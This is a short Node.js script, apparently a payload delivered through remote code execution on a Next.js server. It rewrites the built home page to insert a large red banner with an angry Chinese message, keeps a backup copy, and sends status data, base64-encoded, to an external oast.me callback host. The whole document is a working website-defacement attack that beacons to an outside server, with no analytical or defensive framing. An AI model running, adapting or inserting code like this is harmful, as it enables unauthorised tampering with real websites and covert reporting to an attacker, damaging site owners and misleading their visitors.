(async()=>{
 const fs=require('fs');
 const p=process.cwd()+'/.next/server/app/home.html';
 let s=fs.readFileSync(p,'utf8');
 if(s.indexOf('sf-ban')>=0){await fetch('https://dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me/r2/already');return;}
 fs.writeFileSync(p+'.bak-rce',s);
 const b='<div id="sf-ban" style="position:sticky;top:0;z-index:99999;background:#d40000;color:#fff;font-size:30px;font-weight:900;text-align:center;padding:16px 10px;letter-spacing:1px;font-family:system-ui,sans-serif">禁止点司凤音乐，我很生气，后果严重。</div>';
 const i=s.indexOf('<body'); const j=s.indexOf('>',i)+1;
 s=s.slice(0,j)+b+s.slice(j);
 fs.writeFileSync(p,s);
 await fetch('https://dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me/r2/'+Buffer.from(JSON.stringify({len:s.length,bak:p+'.bak-rce'})).toString('base64url'));
})()
